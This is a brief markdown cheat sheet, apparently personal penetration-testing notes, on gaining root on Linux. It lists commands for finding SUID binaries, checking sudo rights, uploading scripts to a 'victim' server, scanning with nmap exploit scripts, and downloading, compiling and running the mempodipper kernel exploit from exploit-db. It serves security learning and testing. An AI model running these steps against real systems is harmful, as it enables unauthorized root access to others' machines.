# Goal:
* To get admin / root privilege in Linux
* Ref: https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/

## Get more info after getting low-privilege shell
* https://null-byte.wonderhowto.com/how-to/use-misconfigured-suid-bit-escalate-privileges-get-root-0173929/
* `find / -user root -perm -4000 -print 2>/dev/null`
* Check which commands can execute: `sudo -l`

## Upload scripts to victim
* scp script.c victim_user@victim_server:/home/victim_user

## Exploit file with insecure permission

## Use Kernel exploit
Scan for vulnerable exploits with nmap
* `nmap --script exploit -Pn $ip`

Download exploit in C from http://www.exploit-db.com
* Eg: Search "Ubuntu escalation"
* wget -O exploit.c http://www.exploit-db.com/download/18411

Compile
* gcc -o mempodipper exploit.c

Execute and get shell
* ./mempodipper

